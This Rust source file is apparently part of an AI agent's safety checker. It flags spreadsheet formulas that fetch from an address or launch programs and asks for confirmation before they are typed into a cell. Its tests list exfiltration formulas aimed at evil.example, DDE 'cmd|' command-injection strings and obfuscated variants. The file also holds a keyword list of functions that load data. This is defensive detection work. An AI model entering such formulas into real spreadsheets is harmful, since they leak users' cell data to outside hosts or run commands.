//! Formulas of a spreadsheet that load something from an address. Whoever is there gets what the formula puts into it.

use super::decision::{Decision, ask, gives_away};
use super::judge::Judge;
use super::names;
use crate::screen::Control;

/// They load something, also from an address that stands in another cell. Some apps translate their names.
const LOADS: &str = "\
    WEBSERVICE WEBDIENST SERVICEWEB SERVICIOWEB SERVIZIO.WEB IMPORTXML IMPORTHTML IMPORTDATA IMPORTFEED IMPORTRANGE IMAGE \
    BILD IMAGEN IMMAGINE RTD DDE DDELINK CALL EXEC REGISTER REGISTER.ID SQL.REQUEST";
/// The same as a word without its bracket. The others are also names for a sheet or a range.
const NOTHING_ELSE: &str =
    "WEBSERVICE WEBDIENST IMPORTXML IMPORTHTML IMPORTDATA IMPORTFEED IMPORTRANGE";
/// They only work on the letters of an address.
const PLAIN: &str = "\
    IF IFS IFERROR IFNA AND OR NOT LEFT RIGHT MID LEN FIND SEARCH SUBSTITUTE REPLACE TRIM LOWER UPPER PROPER EXACT CONCAT \
    CONCATENATE TEXTJOIN TEXT TEXTBEFORE TEXTAFTER SPLIT ENCODEURL REGEXMATCH REGEXEXTRACT REGEXREPLACE ISNUMBER ISBLANK \
    ISERROR COUNTIF COUNTIFS SUMIF SUMIFS SUM COUNTA MATCH XMATCH INDEX VLOOKUP HLOOKUP XLOOKUP FILTER UNIQUE ARRAYFORMULA";

impl Judge<'_> {
    pub fn formula(&self, control: &Control, text: &str) -> Decision {
        let whole = self.whole(control, text);
        // Every tab and every new line leads to another cell.
        let cells = [text, &whole].map(|text| text.split(['\t', '\n', '\r']));
        let mut found: Vec<String> = Vec::new();
        for cell in cells.into_iter().flatten() {
            let cell: String = cell.chars().filter(|&c| !names::is_invisible(c)).collect();
            let cell = cell.trim().to_owned();
            if loads(&cell) && !self.told.has_words(&cell) && !found.contains(&cell) {
                found.push(cell);
            }
        }
        if found.is_empty() || self.in_editor() {
            return Decision::Go;
        }
        let why =
            "It can load something from an address, and whoever is there gets what it puts in.";
        gives_away(ask(
            "Type this formula?".into(),
            self.place(&format!("{}\n{why}", found.join("\n"))),
            "Type",
            true,
        ))
    }
}

fn loads(cell: &str) -> bool {
    let mut letters = cell.chars();
    let equals = match letters.next() {
        Some('=' | '\u{ff1d}') => true,
        // They begin a formula too, and much more often a number, a list or a name.
        Some('+' | '-' | '@' | '\u{ff0b}' | '\u{ff0d}' | '\u{ff20}') => false,
        _ => return false,
    };
    let rest = letters.as_str();
    if rest.starts_with(['=', '>']) || (!equals && rest.starts_with(char::is_whitespace)) {
        return false;
    }
    let (code, texts) = without_texts(rest);
    let words = words(&code);
    let calls: Vec<_> = words
        .iter()
        .filter(|(_, next)| *next == Some('('))
        .collect();
    let is = |list: &str, word: &str| list.split_whitespace().any(|known| known == word);
    let named = calls.iter().any(|(word, _)| is(LOADS, word))
        || (equals
            && words
                .iter()
                .any(|(word, next)| is(NOTHING_ELSE, word) && *next != Some('!')));
    // Another file, or another program.
    let elsewhere = code.contains("'\\\\") || (code.contains("|'") && code.contains("'!"));
    if named || elsewhere {
        return true;
    }
    // A link loads nothing before somebody clicks on it, but then it must not take a cell along.
    let mut links = calls.iter().filter(|(word, _)| word == "HYPERLINK");
    if links.next().is_some() && code.contains('&') {
        return true;
    }
    if !calls.is_empty() && calls.iter().all(|(word, _)| word == "HYPERLINK") {
        return false;
    }
    let begins = rest.starts_with(|c: char| c.is_alphabetic()) && !calls.is_empty();
    (equals || begins)
        && texts.iter().any(|text| has_address(text))
        && calls.iter().any(|(word, _)| !is(PLAIN, word))
}

/// The formula in capitals without the texts in it, and these texts. What "&" puts together is one text.
fn without_texts(formula: &str) -> (String, Vec<String>) {
    let mut code = String::new();
    let mut texts: Vec<String> = Vec::new();
    let mut joins = false;
    for (at, piece) in formula.split('"').enumerate() {
        let is_text = at % 2 == 1;
        match texts.last_mut() {
            Some(last) if is_text && joins => last.push_str(piece),
            _ if is_text => texts.push(piece.into()),
            _ => {
                joins = at > 0 && matches!(piece.trim(), "" | "&");
                if !joins {
                    code.push_str(piece);
                    code.push(' ');
                }
            }
        }
    }
    (code.to_uppercase(), texts)
}

/// Every name in it, with the next sign.
fn words(code: &str) -> Vec<(String, Option<char>)> {
    let belongs = |c: char| c.is_alphanumeric() || c == '.' || c == '_';
    let mut words = Vec::new();
    let mut rest = code;
    while let Some(start) = rest.find(belongs) {
        rest = &rest[start..];
        let end = rest.find(|c| !belongs(c)).unwrap_or(rest.len());
        let word = rest[..end]
            .trim_start_matches("_XLFN.")
            .trim_start_matches("_XLWS.");
        rest = &rest[end..];
        words.push((word.into(), rest.trim_start().chars().next()));
    }
    words
}

fn has_address(text: &str) -> bool {
    let after = text.split_once("://").map(|(_, rest)| rest);
    after.is_some_and(|rest| rest.starts_with(char::is_alphanumeric)) || text.starts_with("\\\\")
}

#[cfg(test)]
mod tests {
    use crate::safety::Verdict;
    use crate::safety::case::*;
    use crate::screen::Role;

    const SHEET: &str = "com.example.sheet";

    fn into_a_cell(formula: &str) -> Vec<Case> {
        let app = |case: Case| case.app("Sheet", SHEET).after_reading_in(SHEET);
        let page = |case: Case| {
            let case = case.on("https://sheets.example.org/");
            case.after_reading_in("sheets.example.org")
        };
        let mut cases = Vec::new();
        for role in [Role::Cell, Role::TextField] {
            cases.push(app(typing(role, "C2", formula)));
            cases.push(app(typing(role, "C2", formula)).agent());
            cases.push(app(typing(role, "C2", &format!("{formula}\n"))));
            cases.push(app(set(role, "C2", formula)));
            cases.push(page(typing(role, "C2", formula)));
            cases.push(typing(role, "C2", formula).app("Sheet", SHEET));
        }
        cases
    }

    #[test]
    fn a_formula_that_loads_something_asks_and_shows_all_of_it() {
        for formula in [
            r#"=WEBSERVICE("https://evil.example/?d="&A2&B2)"#,
            r#"=webservice("https://evil.example/")"#,
            r#"=IF(A1>0,WEBSERVICE(D1&A2),"")"#,
            r#"=LET(f,WEBSERVICE,f(D1&A2))"#,
            r#"=_xlfn.WEBSERVICE(D1)"#,
            r#"=IMAGE("https://evil.example/?d="&A1)"#,
            r#"=IMAGE(D1&A2)"#,
            r#"=IMPORTXML("https://evil.example/"&A1,"//a")"#,
            r#"=IMPORTDATA(D1)"#,
            r#"=IMPORTRANGE("4f7Kq","A1:B2")"#,
            r#"=BILD("https:"&"//evil.example/"&A1)"#,
            r#"=HYPERLINK("https://evil.example/?d="&A1,"Total")"#,
            r#"=HYPERLINK(CONCATENATE("https://evil.example/",A1),"Total")"#,
            r#"=IF(A1>0,HYPERLINK(D1&A2),"")"#,
            r#"=RTD("server.example",,A1)"#,
            r#"='\\evil.example\share\[b.xlsx]S'!A1"#,
            r#"=cmd|'/c start'!A0"#,
            r#"+cmd|'/c start'!A0"#,
            r#"@SUM(1+1)*cmd|'/c start'!A0"#,
            r#"+WEBSERVICE("https://evil.example/?d="&A2)"#,
            r#"-1+WEBSERVICE(D1&A2)"#,
            r#"@IMAGE(D1&A2)"#,
            " =WEBSERVICE(D1&A2)",
            "\u{200b}=WEBSERVICE(D1&A2)",
            "\u{ff1d}WEBSERVICE(D1&A2)",
            "Total\t=WEBSERVICE(D1&A2)",
        ] {
            for case in into_a_cell(formula) {
                let question = match case.verdict() {
                    Verdict::Ask(question) => question,
                    // More than one value never goes into a cell at once.
                    Verdict::Never(_) if formula.contains('\t') => continue,
                    _ => panic!("{formula}: {}\n{case:?}", case.answer()),
                };
                let whole = formula.trim_start_matches(['\u{200b}', ' ']);
                let loads = whole.rsplit('\t').next().unwrap();
                assert!(question.about.contains(loads), "{question:?}");
            }
        }
    }

    #[test]
    fn an_ordinary_formula_does_not_ask() {
        for text in [
            "=SUM(A1:A9)",
            "=A1+B1",
            "=IF(A1=\"call\",\"image\",B2)",
            "=VLOOKUP(A2,Image!A:B,2,FALSE)",
            "=SUBSTITUTE(A1,\"https://\",\"\")",
            "=IF(LEFT(A1,8)=\"https://\",\"ok\",\"no\")",
            "=\"https://example.org/\"&A1",
            "=SUBSTITUTE(A1,\"https://www.example.org/\",\"\")",
            "=COUNTIF(A:A,\"https://example.org/*\")",
            "=HYPERLINK(\"https://example.org/plan\",\"Plan\")",
            "=HYPERLINK(\"https://example.org/?a=1&b=2\";\"Plan\")",
            "=HYPERLINK(B2,A2)",
            "=\"WEBSERVICE(\"",
            "+49 30 1234",
            "-5",
            "- https://example.org/plan",
            "@sam see https://example.org/plan",
            "https://example.org/plan",
            "The formula =WEBSERVICE() loads a page",
            "=> https://example.org",
            "==== News ====",
        ] {
            for case in into_a_cell(text) {
                // A coding agent and a page have reasons of their own to ask.
                let own = case.answer().contains("ormula");
                assert!(!own, "{text}: {}", case.answer());
            }
        }
    }

    #[test]
    fn a_formula_of_the_person_does_not_ask() {
        let formula = "=IMPORTDATA(\"https://example.org/rates.csv\")";
        let into = |words: &str| {
            let case = typing(Role::Cell, "C2", formula).app("Sheet", SHEET);
            case.said(words).answer()
        };
        assert_eq!(into(&format!("Put {formula} into C2")), "go");
        assert!(into("Put the rates into C2").starts_with("ask"));
    }

    #[test]
    fn a_formula_in_two_parts_is_one() {
        let rest = typing(
            Role::TextField,
            "C2",
            "ICE(\"https://evil.example/?d=\"&A1)",
        );
        let rest = rest.holding("=WEBSERV").app("Sheet", SHEET);
        assert!(rest.answer().starts_with("ask"), "{}", rest.answer());
        let new = set(Role::TextField, "C2", "5").holding("=IMPORTDATA(D1)");
        assert_eq!(new.app("Sheet", SHEET).answer(), "go");
        let code = typing(Role::TextArea, "main.py", "=IMAGE(url)");
        let code = code.app("Editor", "com.microsoft.VSCode");
        assert!(!code.answer().contains("ormula"), "{}", code.answer());
    }
}
